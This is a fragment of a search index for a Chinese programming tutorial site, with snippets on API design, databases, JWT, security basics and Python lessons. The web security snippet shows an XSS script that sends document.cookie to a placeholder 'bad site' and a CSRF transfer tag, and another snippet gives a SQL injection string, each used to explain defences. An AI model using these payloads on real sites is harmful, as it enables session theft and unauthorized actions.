  "t": "HTTP API 设计",
  "s": "后端与数据 · REST、返回格式、状态码",
  "u": "pages/75-api.html",
  "k": " HTTP API 设计 接口是前后端的\"合同\"。 设计得烂，两边天天吵。 一、先看一个烂接口 GET /getUserById?id=1&type=json&ver=2 POST /doLogin GET /deleteUser?id=1 ← 用 GET 删除？！ 问题： 问题 后果 动词当路径 说不清\"操作什么资源\" 用 GET 做删除 会被浏览器预取、爬虫误触 返回格式不统一 前端每个接口都要特判 二、REST：用\"资源 + 动作\" URL 是资源（名词），方法是动作（动词）。 GET /students 查列表 GET /students/1 查一个 POST /students 新建 PUT /students/1 全量更新 PATCH /students/1 部分更新 DELETE /students/1 删除 方法 语义 幂等 GET 查询 ✅ POST 新建 ❌ PUT 全量更新 ✅ PATCH 部分更新 ❌ DELETE 删除 ✅ ::: tip 幂等 = 做多次结果一样 PUT 做十次和一次结果相同； POST 会创建十条。 所以网络超时重试时，DELETE/PUT 安全，POST 要小心。 ::: 三、返回格式统一 json { \"code\": 0, \"message\": \"ok\", \"data\": { \"id\": 1, \"name\": \"张三\" } } 错误"
 },
 {
  "t": "后端入门",
  "s": "后端与数据 · Express / Flask 写接口",
  "u": "pages/76-backend.html",
  "k": " 后端入门 前端管\"看得见\"， 后端管\"数据对不对、谁有权限\"。 一、后端到底在干什么 用户点\"查询成绩\"，背后发生： ① 浏览器发请求：GET /api/scores?studentId=1 ② 后端收到 → 校验身份（你是谁） ③ 校验权限（你能看这个成绩吗） ④ 查数据库 ⑤ 组装 JSON 返回 后端不做界面，它做四件事：收、验、算、存。 二、最小可用的后端 Node + Express ： bash npm init y npm install express cors js const express = require('express') const cors = require('cors') const app = express() app.use(cors()) app.use(express.json()) const students = [{ id: 1, name: '张三', score: 92 }] app.get('/api/students', (req, res) = { res.json({ code: 0, data: students }) }) app.get('/api/students/:id', (req, res) = { const s = students.find(x = x.id === Number(req.par"
 },
 {
  "t": "数据库设计实战",
  "s": "后端与数据 · 从需求到表结构",
  "u": "pages/77-db-design.html",
  "k": " 数据库设计实战 ::: tip 这一篇是速查 想系统学，走课程： [数据库第 4 课：设计表结构](db04 design.html) 。 本篇适合「已经会写、忘了某个细节」时来翻。 ::: 从一个真实需求出发， 把表设计出来。 ::: tip 前置知识 先看 [数据库进阶](48 db advanced.html)。 ::: 一、需求：一个简单的博客 用户可以注册登录 用户可以发文章 文章有分类和标签 用户可以评论 二、拆出实体 实体 说明 用户 user 谁 文章 article 写了什么 分类 category 文章属于哪类 标签 tag 多对多 评论 comment 谁评论了什么 三、建表 sql CREATE TABLE user ( id INT PRIMARY KEY AUTO_INCREMENT, username VARCHAR(50) UNIQUE NOT NULL, password_hash VARCHAR(255) NOT NULL, email VARCHAR(100), created_at DATETIME DEFAULT CURRENT_TIMESTAMP ); CREATE TABLE category ( id INT PRIMARY KEY AUTO_INCREMENT, name VARCHAR(50) NOT NULL ); CREAT"
 },
 {
  "t": "Redis 与缓存",
  "s": "后端与数据 · 缓存、三大问题、安全",
  "u": "pages/78-redis.html",
  "k": " Redis 与缓存 数据库慢，加一层内存就快。 这是最常见的性能优化。 ::: tip 前置知识 先看 [数据库进阶](48 db advanced.html)。 ::: 一、缓存是什么 不用缓存：请求 → 数据库（慢，几毫秒到几百毫秒） 用缓存： 请求 → 内存（快，几十微秒） ↓ 没有才查数据库 二、Redis 是什么 一个内存数据库 ，主要用来做缓存。 特点 说明 存内存 极快 键值结构 key → value 支持过期 SET key val EX 60 多种类型 字符串、哈希、列表、集合 三、跑一个练手 bash docker run d name redis p 6379:6379 redis docker exec it redis redis cli redis SET name \"张三\" GET name SET code \"1234\" EX 300 300 秒后过期 DEL name 四、在代码里用 js const redis = require('redis') const client = redis.createClient() await client.connect() // 读缓存 const cached = await client.get('user:1') if (cached) return JSON.parse(cached) // "
 },
 {
  "t": "Express 中间件",
  "s": "后端与数据 · 执行顺序、错误处理、鉴权",
  "u": "pages/139-express-middleware.html",
  "k": " Express 中间件 后端代码的组织方式， 理解它就理解了 Express。 ::: tip 前置知识 先看 [后端入门](76 backend.html)。 ::: 一、中间件是什么 一个函数，在请求到达路由前（或响应发出前）做点事。 js app.use((req, res, next) = { console.log( ${req.method} ${req.url} ) next() // 交给下一个 }) 签名固定： (req, res, next) 。 不调 next() ，请求就停在这—— 这是\"拦截\"的实现方式 。 二、执行顺序 js app.use(A) app.use(B) app.get('/x', C) 请求 /x 时的顺序： A → B → C → 响应 按注册顺序执行， next() 才往下走。 ::: warn 顺序很重要 js app.get('/user', handler) app.use(auth) // ❌ 太晚了，handler 已经执行 鉴权中间件必须在路由之前注册。 ::: 三、五种范围的中间件 范围 写法 全局 app.use(fn) 路径前缀 app.use('/api', fn) 单个路由 app.get('/x', fn1, fn2, handler) 路由组 app.use('/admin', authMiddleware"
 },
 {
  "t": "鉴权与 JWT",
  "s": "后端与数据 · 会话 vs 令牌、签名、刷新",
  "u": "pages/140-jwt.html",
  "k": " 鉴权与 JWT 登录之后， 服务器怎么知道\"你是谁\"？ ::: tip 前置知识 先看 [Express 中间件](139 express middleware.html)、[HTTP API 设计](75 api.html)。 ::: 一、HTTP 是无状态的 请求1：我登录了（用户名密码） 请求2：我要看我的资料 ← 服务器：你是谁？ 服务器不记得上一次。 所以每次请求都要带上\"凭证\"。 二、三种方案 方案 原理 特点 Session + Cookie 服务端存会话，Cookie 带 ID 传统，占服务端内存 JWT 令牌自带信息，签名防篡改 无状态，适合分布式 OAuth 第三方授权 微信登录、GitHub 登录 三、JWT 长什么样 eyJhbGciOiJIUzI1NiJ9.eyJ1aWQiOjEsIm5hbWUiOiLlvKDkuIkifQ.签名 └──── header ────┘ └────── payload ───────┘ └ sig ┘ 三段用 . 分隔， 中间那段是 Base64 编码的 JSON ： json { \"uid\": 1, \"name\": \"张三\", \"exp\": 1735689600 } ::: danger JWT 不是加密的 Payload 只是 Base64 编码 ，任何人能解开看到内容。 绝对不能放密码、身份证号。 ::: 四、签名的"
 },
 {
  "t": "文件上传",
  "s": "后端与数据 · multipart、安全、分片",
  "u": "pages/141-upload.html",
  "k": " 文件上传 头像、图片、附件—— 上传看着简单，坑不少。 ::: tip 前置知识 先看 [Express 中间件](139 express middleware.html)。 ::: 一、两种上传方式 方式 说明 表单上传 multipart/form data ，适合大文件 Base64 转成字符串塞 JSON， 只适合小图 ::: warn Base64 会变大 编码后体积约 +33% ，而且占内存。 超过 100KB 就别用 Base64。 ::: 二、后端：multer bash npm install multer js const multer = require('multer') const path = require('path') const storage = multer.diskStorage({ destination: (req, file, cb) = cb(null, 'uploads/'), filename: (req, file, cb) = { const ext = path.extname(file.originalname) cb(null, ${Date.now()} ${Math.random().toString(36).slice(2)}${ext} ) } }) const upload = multer({ stora"
 },
 {
  "t": "接口文档与测试",
  "s": "后端与数据 · Swagger、Postman、curl",
  "u": "pages/142-api-doc.html",
  "k": " 接口文档与测试 你写的接口， 别人（包括三个月后的你）要会用。 ::: tip 前置知识 先看 [HTTP API 设计](75 api.html)。 ::: 一、接口文档要写什么 每个接口至少这些： 名称：获取用户列表 方法：GET 路径：/api/users 参数：page, size, keyword 返回：{ code, data: { list, total } } 错误码：401 未登录 示例：完整请求 + 响应 二、三种写文档方式 方式 特点 Markdown 手写 简单，容易过期 Swagger / OpenAPI 代码注解自动生成 Postman 集合 能直接测 三、Markdown 模板 markdown 获取用户列表 GET /api/users 请求参数 参数 类型 必填 说明 page number 否 页码，默认 1 size number 否 每页数量，默认 10 keyword string 否 搜索关键词 请求头 头 说明 Authorization Bearer {token} 响应示例 json { \"code\": 0, \"data\": { \"list\": [{ \"id\": 1, \"name\": \"张三\" }], \"total\": 57 } } 错误码 code 说明 401 未登录 403 无权限 四、Swagger（自动生成） bash "
 },
 {
  "t": "SQL 进阶查询",
  "s": "后端与数据 · 窗口函数、CTE、JOIN 陷阱",
  "u": "pages/143-sql-advanced.html",
  "k": " SQL 进阶查询 会 SELECT 只是开始， 真正干活靠这些。 ::: tip 前置知识 先看 [数据库进阶](48 db advanced.html)。 ::: ![窗口函数，一列算一列](../assets/img/sql.svg) 一、聚合与分组 sql SELECT class_id, COUNT( ) AS cnt, AVG(score) AS avg_score FROM student GROUP BY class_id HAVING avg_score 80 ORDER BY avg_score DESC; 子句 执行顺序 FROM 1 WHERE 2 GROUP BY 3 HAVING 4 SELECT 5 ORDER BY 6 LIMIT 7 ::: tip 记住这个顺序 WHERE 在分组前过滤行，HAVING 在分组后过滤组。 聚合函数只能用在 HAVING 或 SELECT 里。 ::: 二、窗口函数（超有用） 要在每行显示\"班级平均分\"，但不想 GROUP BY 合并行。 sql SELECT name, class_id, score, AVG(score) OVER (PARTITION BY class_id) AS class_avg, RANK() OVER (PARTITION BY class_id ORDER BY score DES"
 },
 {
  "t": "索引原理",
  "s": "后端与数据 · B+树、最左前缀、索引失效",
  "u": "pages/144-index.html",
  "k": " 索引原理 加了索引快 100 倍， 为什么？ ::: tip 前置知识 先看 [数据库进阶](48 db advanced.html)、[SQL 进阶查询](143 sql advanced.html)。 ::: 一、没有索引会怎样 sql SELECT FROM student WHERE id = 500000; 全表扫描 ：从第一行读到最后一行，比较 50 万次。 有索引 ：几次磁盘读取就定位到。 二、B+ 树：索引的底层结构 [50] / \\ [20] [80] / \\ / \\ [10] [30] [70] [90] ↓ ↓ ↓ ↓ 数据 数据 数据 数据 特点 ： 特性 好处 多叉（一个节点很多子节点） 树很矮 （3~4 层能存千万级） 叶子节点有序且相连 范围查询快 数据都在叶子 查询稳定（都要走到叶子） ::: tip 为什么不用二叉树 100 万条数据的二叉树有 20 层， 要 20 次磁盘 IO 。 B+ 树一个节点存几百个 key， 3 层就够 。 ::: 三、聚簇索引 vs 二级索引 InnoDB 的主键索引就是数据本身 （聚簇索引）。 主键索引的叶子节点 → 整行数据 二级索引的叶子节点 → 主键值 → 再去主键索引查整行 这个\"再查一次\"叫回表。 四、覆盖索引（避免回表） sql 有索引 idx_name_age(name, age) SELECT na"
 },
 {
  "t": "事务与隔离级别",
  "s": "后端与数据 · ACID、MVCC、死锁",
  "u": "pages/145-transaction.html",
  "k": " 事务与隔离级别 转账转一半断电了， 钱会不会消失？ ::: tip 前置知识 先看 [数据库进阶](48 db advanced.html)。 ::: 一、事务是什么 一组操作，要么全成功，要么全失败。 sql START TRANSACTION; UPDATE account SET balance = balance 100 WHERE id = 1; UPDATE account SET balance = balance + 100 WHERE id = 2; COMMIT; 中间出错就 ROLLBACK 。 二、ACID 四个特性 字母 含义 靠什么保证 A 原子性 要么全做，要么全不做 undo log C 一致性 数据始终合法 约束 + 应用逻辑 I 隔离性 并发互不干扰 锁 / MVCC D 持久性 提交后不丢 redo log 三、并发会带来什么 问题 现象 脏读 读到别人未提交的数据 不可重复读 同一事务内两次读，结果不一样 幻读 同一事务内两次查，行数变多了 时间 → A: 开始事务 → 读到 100 → 再读 → 变成 200？！（不可重复读） B: → 改数据 → 提交 四、四种隔离级别 级别 脏读 不可重复读 幻读 读未提交 Read Uncommitted ✅ ✅ ✅ 读已提交 Read Committed ❌ ✅ ✅ 可重复读 Repeatable"
 },
 {
  "t": "NoSQL 与选型",
  "s": "后端与数据 · 文档库、缓存、搜索该选谁",
  "u": "pages/146-nosql.html",
  "k": " NoSQL 与选型 不是所有数据都适合塞进 MySQL。 ::: tip 前置知识 先看 [数据库进阶](48 db advanced.html)、[Redis 与缓存](78 redis.html)。 ::: 一、NoSQL 是什么 Not Only SQL ——不只是关系型数据库。 类型 代表 特点 键值 Redis 极快，结构简单 文档 MongoDB 存 JSON，灵活 列族 HBase、Cassandra 海量数据 图 Neo4j 关系网络 搜索 Elasticsearch 全文检索 二、关系型 vs 文档型 MySQL MongoDB 结构 表 + 行 + 列 集合 + 文档 模式 固定 （要建表） 灵活 （随便加字段） 关联 JOIN 内嵌 / 手动 事务 强 4.0 后支持 适合 结构化、强一致 结构多变、快速迭代 同样的数据 sql MySQL CREATE TABLE user (id INT, name VARCHAR(50)); INSERT INTO user VALUES (1, '张三'); js // MongoDB db.user.insertOne({ id: 1, name: '张三', tags: ['vip'], profile: { age: 18 } }) Mongo 不需要预先定义结构。 三、什么时候用 Mongo 适合 ： 数据结"
 },
 {
  "t": "MySQL 配置与调优",
  "s": "后端与数据 · buffer pool、慢查询、备份",
  "u": "pages/189-mysql-config.html",
  "k": " MySQL 配置与调优 装完就用？ 默认配置可能只有 10% 的性能。 ::: tip 前置知识 先看 [MySQL](24 mysql.html)、[索引原理](144 index.html)。 ::: 一、最重要的几个参数 ini [mysqld] 缓冲池：最重要的参数，一般设为物理内存的 50~70% innodb_buffer_pool_size = 4G 连接数 max_connections = 500 字符集 character set server = utf8mb4 collation server = utf8mb4_unicode_ci 日志 slow_query_log = 1 slow_query_log_file = /var/log/mysql/slow.log long_query_time = 1 ::: tip utf8mb4 MySQL 的 utf8 是\"假的\"（3 字节），存不了 emoji。 一律用 utf8mb4 。 ::: 二、慢查询 sql 开启 SET GLOBAL slow_query_log = 'ON'; SET GLOBAL long_query_time = 1; 查看 SHOW VARIABLES LIKE 'slow_query%'; 分析 ： mysqldumpslow 或 pt query digest 。 三、"
 },
 {
  "t": "权限系统设计",
  "s": "后端与数据 · 角色、数据级权限、审计",
  "u": "pages/191-rbac.html",
  "k": " 权限系统设计 谁能看什么、改什么， 是最容易出错的地方。 ::: tip 前置知识 先看 [鉴权与 JWT](140 jwt.html)、[SQL 进阶查询](143 sql advanced.html)。 ::: 一、最基础：角色 用户 → 角色 → 权限 表 存什么 user 用户 role 角色（管理员、编辑、访客） user_role 用户和角色的关系 permission 权限点（user:read、user:delete） role_permission 角色和权限的关系 这就是 RBAC（基于角色的访问控制）。 二、权限粒度 粒度 例子 菜单级 能不能看到\"用户管理\" 按钮级 能不能点\"删除\" 接口级 能不能调 DELETE /users/1 数据级 只能看自己部门的 ::: warn 前端隐藏 ≠ 安全 前端把按钮藏了， 用户还是能直接调接口 。 每个接口都要在后端校验。 ::: 三、接口鉴权 js // 中间件：检查有没有这个权限 function requirePerm(perm) { return (req, res, next) = { if (req.user.permissions.includes(perm)) return next() res.status(403).json({ code: 403, message: '无权限' }) } } "
 },
 {
  "t": "API 版本与兼容",
  "s": "后端与数据 · 破坏性变更、废弃流程",
  "u": "pages/192-api-version.html",
  "k": " API 版本与兼容 接口改了， 老客户端怎么办？ ::: tip 前置知识 先看 [HTTP API 设计](75 api.html)。 ::: 一、三种版本方式 方式 例子 URL 路径 /api/v1/users （最常见） 请求头 Accept: application/vnd.api.v2+json 查询参数 /api/users?version=2 推荐 URL 路径 ，直观、好缓存、好排查。 二、什么是\"破坏性变更\" 变更 是否破坏 新增可选字段 ❌ 不破坏 新增接口 ❌ 不破坏 字段改名 ✅ 破坏 字段类型变 ✅ 破坏 删除字段 ✅ 破坏 修改参数含义 ✅ 破坏 修改默认值 ⚠️ 可能破坏 ::: tip 原则 只加不改不删。 ::: 三、兼容的做法 ① 加字段 json // v1 { \"name\": \"张三\" } // v1 兼容：新增字段 { \"name\": \"张三\", \"nickname\": \"小张\" } 老客户端不认识新字段，会忽略，没问题。 ② 字段改名怎么办 json { \"name\": \"张三\", \"nickname\": \"小张\" } 两个都返回，过渡一段时间再删旧的。 ③ 用枚举扩展 json { \"status\": \"paid\" } // 新增状态：refunded / partial_refunded 老客户端遇到不认识的枚举要有兜底显示。 四"
 },
 {
  "t": "信息安全常识",
  "s": "安全 · 密码、钓鱼、勒索软件、备份",
  "u": "pages/36-security.html",
  "k": " 信息安全常识 不讲黑客技术，只讲 普通人能用上、能救命 的那部分。 ![密码不重复，灾祸少一半](../assets/img/security.svg) 一、密码 三条铁律 1. 一个网站一个密码 （泄露一个不牵连全部） 2. 足够长 （12 位以上，长度比复杂度重要） 3. 不要用个人信息 （生日、手机号、名字拼音） 怎么记住几十个密码 用密码管理器 ，而不是大脑。 工具 说明 Bitwarden 开源免费，推荐 1Password 付费，体验好 浏览器自带 够用，但换设备麻烦 ::: tip 一个好记法：句子取首字母 「我的猫今年三岁喜欢吃鱼」→ WdMjn3sXhCy! —— 有长度、有大小写、有数字。 ::: 双因素认证（2FA） 密码 + 手机验证码/验证器 App。 开了它，密码泄露也不至于立刻完蛋。 优先用 验证器 App （TOTP），比短信安全（短信能被拦截/补卡）。 ::: warn 恢复码 开了 2FA 一定要保存 恢复码 ，存离线。 手机丢了又没恢复码，账号就真的找不回来了。 ::: 二、HTTPS 与证书 地址栏那把锁，表示： 你到网站的数据是 加密的 你访问的 确实是这个域名 （证书验证过） 但 HTTPS 不代表网站是好人 ——钓鱼网站也能申请证书。 ::: danger 一个常见误解 「有锁就是安全的」——错。 锁只证明\"传输安全 + 身份对应\"，"
 },
 {
  "t": "网络安全进阶",
  "s": "安全 · 端口、注入、XSS、服务器加固",
  "u": "pages/69-net-security.html",
  "k": " 网络安全进阶 知道攻击怎么来， 才知道怎么防。 ::: tip 前置知识 先看 [信息安全常识](36 security.html)。 ::: 一、端口：服务的门 一台机器有 65535 个端口，常用的是这些： 端口 服务 21 FTP 22 SSH 80 HTTP 443 HTTPS 3306 MySQL 3389 远程桌面 6379 Redis ::: danger 别把这些暴露到公网 3306（数据库）、6379（Redis）、3389（远程桌面）暴露在公网， 几小时内就会被打 。 云服务器一定要配 安全组 ，只放行必要端口。 ::: 二、常见攻击类型 攻击 原理 怎么防 暴力破解 不停试密码 强密码 + 失败锁定 + fail2ban SQL 注入 把 SQL 塞进输入框 参数化查询 XSS 把脚本塞进页面 转义输出、CSP CSRF 借用你的登录态发请求 Token 校验 中间人 截获通信 用 HTTPS DDoS 海量请求压垮 CDN、云防护 钓鱼 骗你输入密码 看域名 三、SQL 注入长什么样 sql 程序里这样拼字符串（危险） \"SELECT FROM user WHERE name = '\" + input + \"'\" 输入：' OR '1'='1 变成： SELECT FROM user WHERE name = '' OR '1'='1' 结果：查出所有用户"
 },
 {
  "t": "数字安全习惯",
  "s": "安全 · 十分钟加固、识别诈骗",
  "u": "pages/91-digital-safety.html",
  "k": " 数字安全习惯 不是技术问题， 是习惯问题。 ::: tip 前置知识 先看 [信息安全常识](36 security.html)。 ::: 一、十分钟能做完的加固 □ 主邮箱开 2FA □ 支付类开 2FA □ 换掉重复密码 □ 装密码管理器 □ 手机开\"查找设备\" □ 重要文件备份第二处 □ 关掉不用的 App 授权 二、诈骗的四个信号 信号 说明 催你 \"马上\"\"立刻\"\"否则冻结\" 要转账 任何理由的转账请求 要验证码 客服永远不会要验证码 陌生链接 短链接、奇怪域名 ::: danger 一条铁律 任何人（包括自称客服、警察、领导）要你转账或给验证码，都是骗子。 挂掉，自己打官方电话核实。 ::: 三、识别钓鱼网站 看三个地方： 1. 域名 （ taobao.com vs taoba0.com ） 2. HTTPS 锁 （有锁不代表安全，但没锁一定不行） 3. 页面细节 （错别字、图片模糊） 最稳的方法 ：不用链接，自己打开官网。 四、公共设备与网络 场景 做法 网吧/图书馆电脑 用完退出所有账号，不开\"记住密码\" 公共 Wi Fi 不登网银，优先用手机热点 借别人手机 用无痕模式 共享电脑 检查有没有\"记住我\" 五、隐私设置 平台 建议 微信 关闭\"通过手机号找到我\"（按需） 社交账号 限制陌生人可见 手机 App 只给必要权限（通讯录、位置、相册） 浏览器 关闭第三方 "
 },
 {
  "t": "密码学入门",
  "s": "安全 · 对称/非对称、哈希、签名",
  "u": "pages/175-crypto.html",
  "k": " 密码学入门 加密、签名、哈希—— 安全的地基。 ::: tip 前置知识 先看 [信息安全常识](36 security.html)。 ::: 一、三类技术 技术 用途 例子 对称加密 加密数据 AES 非对称加密 密钥交换、签名 RSA、ECC 哈希 摘要、存密码 SHA 256、bcrypt 二、对称加密 加密和解密用同一把钥匙。 明文 + 密钥 → 密文 密文 + 密钥 → 明文 优点 缺点 快 密钥怎么安全地给对方 AES 是标准，256 位足够安全。 三、非对称加密 公钥加密，私钥解密（或反过来）。 A 生成一对密钥：公钥、私钥 A 把公钥给所有人 B 用 A 的公钥加密 → 只有 A 的私钥能解 算法 用途 RSA 老牌，密钥长 ECC 更短更快，现在主流 ::: warn 非对称很慢 只用它来\"交换对称密钥\"，实际数据用对称加密。 这就是 HTTPS 的做法。 ::: 四、哈希 单向：能算出指纹，不能还原。 bash echo n \"hello\" sha256sum 特性 说明 定长 不管输入多长，输出固定长度 雪崩 改一个字符，结果完全不同 不可逆 无法从哈希推回原文 抗碰撞 很难找到两个不同输入同哈希 五、密码怎么存 ❌ 明文 ❌ MD5（太快，能爆破） ❌ SHA 256（还是太快） ✅ bcrypt / scrypt / Argon2（慢哈希 + 加盐） p"
 },
 {
  "t": "Web 安全攻防",
  "s": "安全 · XSS、CSRF、注入、越权",
  "u": "pages/176-web-security.html",
  "k": " Web 安全攻防 知道自己怎么被打， 才知道怎么防。 ::: tip 前置知识 先看 [网络安全进阶](69 net security.html)、[密码学入门](175 crypto.html)。 ::: 一、XSS（跨站脚本） 把脚本塞进你的页面，在别人浏览器里执行。 类型 说明 存储型 存进数据库，谁看谁中 反射型 骗你点链接 DOM 型 前端 JS 自己写进去的 html <! 用户评论里提交 <script fetch('http://坏站/?c='+document.cookie)</script 防护 ： js // ✅ 用 textContent el.textContent = userInput // ❌ 用 innerHTML el.innerHTML = userInput ::: danger Vue 的 v html v html 会直接渲染 HTML。 用户输入绝对不能进 v html 。 ::: 二、CSRF（跨站请求伪造） 借用你的登录态，替你发请求。 你登录了银行 → 访问坏网站 坏网站自动提交：<img src=\"http://bank/transfer?to=坏人&amount=1000\" 浏览器带着你的 Cookie 发出去 → 转账成功 防护 ： 方法 说明 CSRF Token 表单里带一个随机令牌 SameSite Cookie S"
 },
 {
  "t": "等保与合规入门",
  "s": "安全 · 等级保护、PIPL、数据分级",
  "u": "pages/177-compliance.html",
  "k": " 等保与合规入门 公司为什么天天搞安全整改？ 因为要过等保。 ::: tip 前置知识 先看 [信息安全常识](36 security.html)。 ::: 一、等保是什么 网络安全等级保护 ——中国的信息安全基本制度。 分五级： 一级：自主保护（一般系统） 二级：指导保护（多数企业系统） 三级：监督保护（重要系统，最常见） 四级：强制保护（金融、能源） 五级：专控保护（极高） 大部分公司要做的是\"等保二级/三级\"。 二、等保要做什么 定级 → 备案 → 建设整改 → 测评 → 监督检查 阶段 内容 定级 确定是几级 备案 到公安备案 整改 按标准补安全措施 测评 找测评机构打分 年检 每年复查 三、三级的主要要求（了解） 方面 要求 物理 机房有门禁、消防、监控 网络 区域划分、访问控制、入侵防范 主机 身份鉴别、漏洞修补、日志审计 应用 身份鉴别、访问控制、数据完整性 数据 备份恢复、加密传输 管理 制度、人员、应急预案 四、常见整改项 □ 强密码策略 □ 登录失败锁定 □ 操作日志留存 6 个月 □ 数据库审计 □ 数据备份与恢复演练 □ 漏洞扫描与修复 □ 边界防火墙 □ 运维审计（堡垒机） 五、个人也要注意 场景 要求 收集用户信息 要告知、要同意 存储身份证号 要加密、要最小化 数据出境 有严格限制 泄露事件 要报告 六、个人信息保护法（PIPL） 核心几条 ： ① 收"
 },
 {
  "t": "数据隐私与脱敏",
  "s": "安全 · 最小必要、掩码、日志红线",
  "u": "pages/178-privacy.html",
  "k": " 数据隐私与脱敏 用户的数据， 不是你的数据。 ::: tip 前置知识 先看 [等保与合规入门](177 compliance.html)。 ::: 一、哪些算个人信息 类型 例子 身份标识 姓名、身份证、护照 联系 手机、邮箱、地址 生物 指纹、人脸、声纹 账号 用户名、密码 行为 浏览记录、位置轨迹 设备 IMEI、MAC、IP 能单独或组合识别到具体个人的，都算。 二、最小必要原则 注册要手机号？—— 需要（要发验证码） 注册要身份证？—— 通常不需要 注册要家庭住址？—— 不需要 每个字段都要能回答\"为什么必须要\"。 三、脱敏的四种方法 ① 掩码 js const maskPhone = (p) = p.replace(/(\\d{3})\\d{4}(\\d{4})/, '$1 $2') maskPhone('13812345678') // 138 5678 ② 哈希 js const hash = crypto.createHash('sha256').update(id).digest('hex') 不可逆，用于比对而非展示。 ③ 加密 js // 可逆，能还原（需要密钥） const encrypted = encrypt(idCard) ④ 假数据 姓名：张三 → 用户001 手机：138xxxx → 随机生成 测试环境必须用假数据。 ::: danger 别拿生产数"
 },
 {
  "t": "编程语言地图",
  "s": "编程世界 · 每种语言被造出来解决什么",
  "u": "pages/38-languages.html",
  "k": " 编程语言地图 语言不是越多越好。 知道每种语言\"被造出来是为了解决什么\"，比会写更重要。 一张表看懂 语言 诞生 主要用途 特点 C 1972 操作系统、嵌入式 快、底层、要自己管内存 C++ 1985 游戏引擎、桌面软件 C + 面向对象，复杂 Java 1995 企业后端、安卓 跨平台、生态巨大 Python 1991 数据分析、AI、脚本 语法简单，慢但够用 JavaScript 1995 网页（唯一选择） 浏览器里只能用它 TypeScript 2012 大型前端 JS + 类型检查 Go 2009 云原生、后端服务 简单、并发强 Rust 2010 系统、高性能 内存安全，学习曲线陡 SQL 1974 数据库查询 不是通用语言，但必学 HTML/CSS — 网页结构/样式 不算编程语言，但前端必会 怎么选 你的目标决定语言 想做什么 学什么 网页 / 前端 HTML → CSS → JavaScript → Vue/React 数据分析 / AI Python 后端服务 Java / Go / Python / Node.js 游戏 C （Unity）/ C++（Unreal） 安卓 App Kotlin / Java 苹果 App Swift 系统 / 驱动 C / Rust 脚本 / 自动化 Python / Shell / PowerShell ::: tip 别"
 },
 {
  "t": "算法与数据结构",
  "s": "编程世界 · 复杂度、栈队列、哈希、二分",
  "u": "pages/39-algorithm.html",
  "k": " 算法与数据结构入门 不用学得很深，但 这几个概念必须知道 ——面试要问，写代码要懂。 什么是算法 解决问题的步骤。 同一件事，做法不同，效率差几十倍。 从 1 加到 100： 笨办法：循环加 100 次 聪明： (1+100) × 50 = 5050 时间复杂度：怎么衡量\"快\" 用 O() 表示「数据量变大时，耗时怎么变」。 复杂度 名字 例子 O(1) 常数 数组按下标取 O(log n) 对数 二分查找 O(n) 线性 遍历一遍 O(n log n) — 好的排序 O(n²) 平方 双重循环 O(2ⁿ) 指数 暴力枚举子集 ::: tip 直观感受 n = 1000 时： O(n)：1000 次 O(n²)：100 万次 O(2ⁿ)： 天文数字 这就是为什么\"能跑\"和\"能跑对\"是两回事。 ::: 常见数据结构 结构 特点 现实比喻 数组 连续存放，按下标快，插入慢 一排储物柜 链表 靠指针连，插入快，查找慢 手拉手的人 栈 后进先出（LIFO） 一摞盘子 队列 先进先出（FIFO） 排队买饭 哈希表 键值对，查找接近 O(1) 字典 树 分层结构 文件夹 图 点 + 边 地铁线路图 哈希表为什么这么快 它把 key 用一个函数算成一个数字，直接定位到位置—— 不用一个个找。 js const map = new Map() map.set('张三', 18) // 存 map"
 },
 {
  "t": "Python 学习路线",
  "s": "Python 课程 · 从零到能写东西：八课地图",
  "u": "pages/py00-track.html",
  "k": " Python 学习路线：从零到能写东西 这不是一篇知识点， 是一门课的地图。 ![九课，从装环境到写程序](../assets/img/c python.svg) 一、这门课假设你什么都不会 如果你： 没写过一行代码 不知道\"变量\"\"函数\"是什么 装软件都要查教程 那这门课就是给你写的。 每一课都从\"为什么需要这个东西\"讲起，不假设你懂任何术语。 二、学完能做什么 阶段 能力 前 3 课 能写计算器、猜数字这类小脚本 前 5 课 能处理一批数据（比如统计成绩） 前 7 课 能读写文件、做小工具 全部学完 能写一个完整的命令行程序 注意：Python 能做的事很多（爬虫、AI、网站），这门课只教你\"用 Python 写程序\"这件事本身。 具体方向要另外学。 三、课程顺序（九课已全部上线） 课 标题 学完你会 01 [装好环境，跑起第一个程序](py01 setup.html) 在终端里跑 hello.py 02 [变量与数据类型](py02 types.html) 存数据、做计算、处理文字 03 [条件与循环](py03 flow.html) 让程序会判断、会重复 04 [函数](py04 function.html) 把代码打包复用 05 [列表与字典](py05 container.html) 一次处理一批数据 06 [文件与异常](py06 file.html) 读写文件、处"
 },
 {
  "t": "第 1 课：装环境跑第一个程序",
  "s": "Python 课程 · hello.py、print、input、读报错",
  "u": "pages/py01-setup.html",
  "k": " 第 1 课：装好环境，跑起第一个程序 这一课结束时， 你的屏幕上会打出你自己写的字。 这一课在整条路的哪里 第1课 ← 你在这里 第2课 变量 第3课 条件和循环 ... 这是唯一一课只讲\"装东西\"的。装好就再也不用了。 一、Python 是什么（一句话） 一个能让电脑听你指挥的工具。 你写一行字，它照做。比如： python print(\"你好\") 电脑就会在屏幕上显示\"你好\"。 就这么简单。 后面所有复杂的东西，都是这句话的叠加。 二、装 Python Windows 1. 打开 python.org/downloads 2. 点黄色的 Download Python 3.x 3. 运行下载的 exe 4. 关键一步 ：安装第一屏， 勾选 Add Python to PATH 5. 点 Install Now ::: danger 忘了勾 PATH 怎么办 那你在命令行里敲 python 会提示\"不是内部或外部命令\"。 解决 ：重新运行安装包 → Modify → 勾上 PATH。 或者卸载重装，这次记得勾。 ::: 验证装好了 打开命令行： Windows：按 Win + R ，输入 cmd ，回车 Mac：打开\"终端\" Linux： Ctrl + Alt + T 敲： bash python version 看到 Python 3.12.x 之类，就成功了。 ::: wa"
 },
 {
  "t": "第 2 课：变量与数据类型",
  "s": "Python 课程 · int/float/str/bool/None、类型转换",
  "u": "pages/py02-types.html",
